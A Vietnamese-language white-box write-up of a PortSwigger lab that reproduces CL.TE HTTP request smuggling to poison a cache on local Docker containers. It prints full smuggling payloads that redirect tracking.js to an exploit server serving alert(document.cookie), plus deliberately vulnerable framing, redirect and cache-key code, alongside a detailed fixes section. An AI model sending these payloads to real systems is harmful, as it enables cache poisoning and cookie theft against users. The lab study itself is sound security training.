# Lab: Exploiting HTTP request smuggling to perform web cache poisoning

> **PortSwigger Web Security Academy — EXPERT (Chuyên gia)** · tái hiện dạng white-box (Python + Docker, front-end/back-end CL.TE tùy chỉnh)
>
> **Định dạng lab ID gốc:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Mục tiêu:** thực hiện một cuộc tấn công request smuggling (buôn lậu request) để đầu độc bộ nhớ đệm (cache) nhằm khiến các request kế tiếp tới `/resources/js/tracking.js` bị chuyển hướng (redirect) tới exploit server, nơi phục vụ `alert(document.cookie)`.
> **Điều kiện tiên quyết:** hiểu về [HTTP request smuggling](https://portswigger.net/web-security/request-smuggling) (buôn lậu request) và [web cache poisoning](https://portswigger.net/web-security/web-cache-poisoning) (đầu độc bộ nhớ đệm web).

Một bản tái hiện thực hành kiểu white-box: thay vì click mù quáng (black-box), bạn đọc chính xác logic phân khung (framing) của cả hai server, lần theo một desync CL.TE xuyên qua một kết nối keep-alive dùng chung, và tái tạo nguyên văn từng byte lời giải chính thức trên chính các container của bạn.

---

## 1. TL;DR — chạy ngay

```bash
docker compose up --build
```

Lab không cần chỉnh sửa file `hosts` (DNS wildcard `lvh.me` → `127.0.0.1`):

| Dịch vụ | URL | Chạy gì |
|---|---|---|
| `frontend` | http://academy.lvh.me:3300 | **proxy chỉ dùng CL + cache khóa theo URL** — điểm vào của cuộc tấn công |
| `backend` | nội bộ (`backend:3001`) | **origin hiểu TE (chunked)** với redirect dễ bị tấn công |
| `exploit-server` | http://127.0.0.1:8893 | Hạ tầng của kẻ tấn công — phục vụ `/post` dưới dạng `text/javascript` |
| (exploit payload) | http://127.0.0.1:8893/post | `alert(document.cookie)` |

Không có Docker? `pip install -r requirements.txt`, rồi chạy `python backend.py` + `python frontend.py` (Python ≥ 3.11) và trỏ `BACKEND_URL` về backend.

```bash
# Rebuild after editing code
docker compose up --build -d
# Flush the front-end cache (re-do the lab cleanly)
curl -s 'http://127.0.0.1:3300/reset' -H 'Host: academy.lvh.me:3300' >/dev/null
# Watch the desync live
docker compose logs -f backend
```

---

## 2. Thử thách

Hai server nằm phía trước trình duyệt của nạn nhân:

```
browser ──► frontend (:3300)  ──►  backend (:3001)
            • frames bodies by Content-Length ONLY
            • caches GET responses keyed on the URL
            • ONE persistent keep-alive connection to the backend
                                        • honours Transfer-Encoding: chunked
                                        • keep-alive + buffered reads
```

Bởi vì hai server phân khung phần thân request **khác nhau**, một request duy nhất
có thể bị phân tách theo hai cách:

- **Front-end (CL):** đọc phần thân cho đến hết `Content-Length`.
- **Back-end (TE):** đọc phần thân dạng chunked; sau chunk `0`, toàn bộ byte
  còn lại trong bộ đệm kết nối được phân tích như **request tiếp theo**.

Sự bất đồng đó chính là **desync CL.TE**. Kẻ tấn công chế tạo một request
"ngắn" đối với front-end (theo CL của nó) nhưng phần *byte còn lại* của nó lại
là một request thứ hai trọn vẹn đối với back-end:

```http
POST / HTTP/1.1
Host: academy.lvh.me:3300
Content-Type: application/x-www-form-urlencoded
Content-Length: 158                 ← front-end reads exactly 158 bytes
Transfer-Encoding: chunked          ← back-end ignores CL, dechunks

0                                   ← back-end stops body here

GET /post/next?postId=3 HTTP/1.1    ← …so THIS stays buffered as the NEXT request
Host: anything
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

Request bị buôn lậu mang một **header `Host` do kẻ tấn công kiểm soát**, và
redirect `/post/next` của back-end được xây dựng **từ `Host`**:

```
GET /post/next?postId=3  →  302  Location: http://<Host>/post?postId=4
```

Front-end tiêu thụ đúng MỘT response cho mỗi request được chuyển tiếp trên kết
nối back-end dùng chung của nó — nên khi request vô hại `GET /resources/js/tracking.js`
của nạn nhân chảy qua, front-end nuốt phải **302 bị buôn lậu** (response mà
backend sản sinh cho request bị buôn lậu) và **lưu nó vào bộ nhớ đệm dưới URL
của nạn nhân**. Từ đó, mọi request sạch tới `/resources/js/tracking.js` đều được
phục vụ redirect bị đầu độc → trình duyệt đi theo nó tới exploit server →
`alert(document.cookie)` chạy ngay trong origin của lab.

Bắt đầu từ đây:

```
http://academy.lvh.me:3300/            →  open a post → "Next post"
http://127.0.0.1:8893/                 →  exploit editor
```

---

## 3. Lời giải từng bước (mô phỏng lời giải chính thức, trên các host cục bộ)

### Bước 1 — khảo sát ứng dụng và cơ chế cache

Mở trang chủ và một bài đăng blog. Front-end lưu các request GET vào cache với
khóa là URL (`X-Cache: hit|miss`). Tài nguyên mục tiêu là `/resources/js/tracking.js`,
được mọi trang tải về:

![Bước 1 - trang chủ đang tải tracking.js](evidence/step-1-home.png)

### Bước 2 — xác nhận desync CL.TE (phát hiện)

Gửi POST buôn lậu với `Host: anything` trong request **bị buôn lậu** (xem payload
thô ở [§2](#2-thử-thách)). Sau đó gửi bất kỳ request sạch nào, ví dụ `GET /`.
Nếu desync hoạt động, request đó sẽ được backend trả lời bằng 302 cho `/post/next`
*bị buôn lậu*:

```
GET / HTTP/1.1
Host: academy.lvh.me:3300

→ 302 Found   Location: http://anything/post?postId=4
```

> ⚠ Lưu ý về race condition (giống lab chính thức): backend thực thi request bị
> buôn lậu theo mốc thời gian riêng của nó, nên lần thử đầu tiên có thể trả về
> một `200` bình thường. Lặp lại POST/GET vài lần — lab chính thức cảnh báo
> đúng điều này.

### Bước 3 — đầu độc bộ nhớ đệm (cache)

Trỏ `Host` bị buôn lậu về **exploit server** và gửi lại đúng POST đó:

```
POST / HTTP/1.1
Host: academy.lvh.me:3300
Content-Type: application/x-www-form-urlencoded
Content-Length: 158
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: 127.0.0.1:8893
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

Sau đó truy cập URL của nạn nhân — **sạch sẽ, không có bất kỳ header buôn lậu nào**:

```
GET /resources/js/tracking.js HTTP/1.1
Host: academy.lvh.me:3300
Connection: close

→ 302 Found   Location: http://127.0.0.1:8893/post?postId=4   X-Cache: miss
```

Front-end đã lưu 302 của request bị buôn lậu **dưới khóa
`/resources/js/tracking.js`**. Lặp lại GET — lần nào cũng nhận redirect bị
đầu độc (`X-Cache: hit`):

Bản ghi thô ([evidence/raw-smuggling-transcript.txt](evidence/raw-smuggling-transcript.txt)):

```text
--- POISON ----------------------------------------------------------
then:  GET /resources/js/tracking.js   (clean, no headers)
=> 302 Found   Location: http://127.0.0.1:8893/post?postId=4   X-Cache: miss

--- VICTIM visits — repeat clean GET 4x ----------------------------
#1: 302 ... /post?postId=4   X-Cache: hit
#2: 302 ... /post?postId=4   X-Cache: hit
#3: 302 ... /post?postId=4   X-Cache: hit
#4: 302 ... /post?postId=4   X-Cache: hit
```

### Bước 4 — dàn dựng và phân phối payload

Mở exploit editor và xác nhận body được lưu cho `/post`
(`alert(document.cookie)`, được phục vụ dưới dạng `text/javascript`):

![Bước 2 - exploit server editor](evidence/step-2-exploit-editor.png)

![Bước 3 - exploit payload phục vụ tại /post](evidence/step-3-exploit-post.png)

```
GET http://127.0.0.1:8893/post  →  200  text/javascript  alert(document.cookie)
```

Giờ tải lại trang chủ: thẻ `<script src="/resources/js/tracking.js">` của nó
nhận được 302 bị đầu độc, trình duyệt đi theo tới `/post`, và
`alert(document.cookie)` thực thi **ngay trong origin của lab** — giá trị cookie
chính là của nạn nhân. Tiếp tục tái đầu độc (mục cache hết hạn sau `CACHE_TTL`,
mặc định 60 s) cho đến khi lần tải trang của nạn nhân rơi vào cửa sổ bị đầu độc.

---

## 4. White-box: mã nguồn dễ bị tấn công thực sự trông như thế nào

Toàn bộ nội dung dưới đây nằm trong [`frontend.py`](frontend.py), [`backend.py`](backend.py)
và [`http_io.py`](http_io.py) — hãy nghiên cứu các chú thích ngay trong mã nguồn.

**Phân khung phía front-end: chỉ dùng Content-Length** (`frontend.py` → `read_client_request`):

```python
# Transfer-Encoding is deliberately IGNORED (no chunked support)
body = b""
if "content-length" in headers:
    body = conn.read_exact(int(headers["content-length"]))
return head + b"\r\n\r\n" + body
```

**Phân khung phía back-end: TE thắng** (`http_io.py` → `read_body`, được `backend.py` sử dụng):

```python
te = headers.get("transfer-encoding", "")
if "chunked" in te.lower():
    return conn.read_chunked()     # stops at the 0-chunk; the REST stays buffered
cl = headers.get("content-length")
if cl:
    return conn.read_exact(int(cl))
return b""
```

**Redirect dễ bị tấn công** (`backend.py` → `/post/next`):

```python
loc = f"{SCHEME}://{host}/post?postId={pid}"   # host = the (smuggled) Host header
return http_response(302, {"Location": loc, ...})
```

**Khóa cache bỏ qua mọi thứ ngoài URL** (`frontend.py` → `cache_key`):

```python
parts = request_line.split(" ")
return parts[1] if len(parts) >= 2 else request_line   # path+query only
```

**Sự gán sai (misassociation)** — front-end tiêu thụ đúng MỘT response cho mỗi
request được chuyển tiếp trên một kết nối back-end bền vững duy nhất của nó
(`frontend.py` → `forward`), nên một response được sinh ra cho request *bị buôn
lậu* lại bị gán cho request *vô hại kế tiếp*.

**Luồng dữ liệu của cuộc tấn công:**

```
attacker
   │  POST / (CL=158 frames the whole thing for the front-end)
   │         TE:chunked frames only up to "0" for the back-end
   ▼
frontend forwards 158+ header bytes  →  backend
   │
   ▼  backend dechunks at "0"; "GET /post/next?postId=3 Host:127.0.0.1:8893…" stays BUFFERED
   │
   ├─ (front-end reads ONE response = the 404/200 of the POST itself)
   ▼
victim:  GET /resources/js/tracking.js  →  frontend  →  backend (same connection)
   │
   ▼  backend answers the BUFFERED smuggled GET first:
   │  302  Location: http://127.0.0.1:8893/post?postId=4
   │
   ▼  front-end reads that ONE response and attributes it to tracking.js
   cache["/resources/js/tracking.js"] = 302 → exploit server
   │
   ▼  every clean GET /resources/js/tracking.js → X-Cache: hit → 302 → alert(document.cookie)
```

Cuộc khai thác này đòi hỏi bốn điều kiện:

```text
Front-end and back-end disagree on framing (CL.TE desync)
        +
The smuggled request's response is built from an attacker-controllable header (Host)
        +
The front-end keeps ONE persistent connection and consumes exactly one response per request (misassociation)
        +
The victim's URL is cacheable and keyed without the Host header
        =
One crafted POST poisons the cache for the victim's next request
```

Bỏ đi bất kỳ một trong số chúng là chuỗi tấn công gãy.

---

## 5. Các khái niệm request smuggling bạn có thể quan sát trong lab này

1. **CL.TE so với TE.CL.** Khi cả hai header cùng tồn tại, *server nào* thắng?
   Ở đây front-end thắng theo **CL** còn back-end thắng theo **TE** → các byte
   dư trở thành một request thứ hai trọn vẹn. (Cấu hình ngược lại, TE.CL, là
   lab chị em của lab này.)
2. **Phân khung front-end ≠ ranh giới tin cậy (trust boundary).** Front-end
   quyết định request kết thúc ở đâu cho *logic proxy của nó* (chuyển tiếp +
   cache), nhưng back-end mới là nơi quyết định điều nó *thực thi*. Sự khác
   biệt đó chính là lỗ hổng.
3. **Keep-alive + buffering = cơ chế vận chuyển.** Request bị buôn lậu được
   thực thi trên cùng một kết nối TCP với request vô hại kế tiếp; nếu không có
   tái sử dụng kết nối, desync không có cách nào "rò rỉ" vào một request sau đó.
4. **Gán sai một-response-mỗi-request (misassociation).** Một proxy chỉ đọc
   đúng một response cho mỗi request được chuyển tiếp có thể bị lừa để gán một
   response vốn dành cho request bị buôn lậu cho một request vô hại — đó là
   cách 302 rơi vào mục cache của nạn nhân.
5. **Đầu vào không nằm trong khóa (unkeyed input) và cache.** Ngay cả một cache
   hoàn toàn bình thường cũng bị đầu độc nếu response nó lưu phụ thuộc vào thứ
   gì đó nằm ngoài khóa của nó (ở đây: Host bị buôn lậu thông qua 302 bị gán sai).

---

## 6. Xác minh không cần trình duyệt

Cuộc tấn công cần kiểm soát CL/TE thô, nên các bài test dùng socket trần:

```bash
# Full end-to-end chain (detection → poison → repeat → exploit):
python tests/verify_smuggling.py
```

```bash
# Manual detection, any tool that lets you control framing (Burp Repeater):
POST / HTTP/1.1
Host: academy.lvh.me:3300
Content-Type: application/x-www-form-urlencoded
Content-Length: 158
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: anything
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1

# then a clean request:
GET /resources/js/tracking.js HTTP/1.1
Host: academy.lvh.me:3300
Connection: close
# → 302, Location: http://127.0.0.1:8893/post?postId=4, X-Cache: hit (after repeat)
```

---

## 7. Các cách khắc phục

Không có `secure_server.py` ở đây vì lab là một desync ở **tầng giao thức**,
không phải một dòng mã cụ thể — nhưng chính codebase này cho thấy chính xác
từng tầng đã hỏng ở đâu. Chỉ cần áp dụng một trong các cách khắc phục dưới đây
là chuỗi tấn công gãy:

| Tầng | Hành vi dễ bị tấn công | Cách khắc phục |
|---|---|---|
| Phân khung front-end | chỉ dùng CL và chuyển tiếp nguyên vẹn `Transfer-Encoding` | từ chối/chuẩn hóa các request mang đồng thời cả CL lẫn TE (RFC 7230 §3.3.3) |
| Kết nối front-end | một kết nối keep-alive bền vững, một response mỗi request | kết thúc/chờ response tường minh cho từng request; đóng kết nối khi có bất kỳ sự mơ hồ phân khung nào |
| Redirect back-end | `Location` được xây từ header `Host` | xây từ tên server chuẩn hóa (canonical); kiểm tra/cho phép Host theo danh sách trắng |
| Khóa cache | chỉ gồm path+query | đưa `Host` vào khóa (và `Vary` trên mọi header ảnh hưởng tới response) |
| Khả năng cache của 3xx | cache các response 302 một cách mù quáng | không cache redirect ra ngoài; chỉ cache redirect nội bộ, được khóa đầy đủ |

Phòng thủ theo chiều sâu (defence in depth) đạt chuẩn production:

- Proxy/Chuẩn hóa: phân tích request nghiêm ngặt tại **biên** (edge) (từ chối
  các tổ hợp CL+TE), và dùng HTTP/2 end-to-end (không còn chỗ cho header
  smuggling).
- Không bao giờ tin `Host`/`X-Forwarded-*` cho việc định tuyến hoặc redirect
  trừ khi chúng được một trung gian đáng tin cậy thiết lập.
- Cache: khóa theo `Host` + URL, `Vary` trên mọi header mà origin tiêu thụ, và
  không bao giờ lưu một redirect có đích không hoàn toàn nội bộ.
- Dùng `Connection: close` giữa proxy và origin cho lưu lượng không đáng tin
  cậy, hoặc tạm dừng chế độ kết nối bền vững cho tới khi response đã được khớp
  đầy đủ với request của nó.

---

## 8. Danh sách kiểm tra kiến thức

- [ ] Giải thích vì sao phân khung CL của front-end và phân khung TE của back-end tạo ra desync.
- [ ] Giải thích vì sao request bị buôn lậu được thực thi như request của nạn nhân (keep-alive + buffering).
- [ ] Giải thích cách header `Host` bị buôn lậu điều khiển `Location` của 302.
- [ ] Giải thích vì sao front-end cache 302 dưới `/resources/js/tracking.js` (gán sai/misassociation).
- [ ] Trình diễn phát hiện (`Host: anything`) rồi đầu độc (`Host: 127.0.0.1:8893`).
- [ ] Xác nhận các GET sạch lặp lại đều bị đầu độc (`X-Cache: hit`).
- [ ] Giải thích race condition: vì sao lần thử POST/GET đầu tiên có thể không đầu độc được cache.

---

*Bản tái hiện white-box cho [bộ sưu tập write-up PortSwigger Labs](../../README.md). Nguồn: PortSwigger Web Security Academy — [Exploiting HTTP request smuggling to perform web cache poisoning](https://portswigger.net/web-security/request-smuggling/exploiting/lab-exploiting-http-request-smuggling-to-perform-web-cache-poisoning).*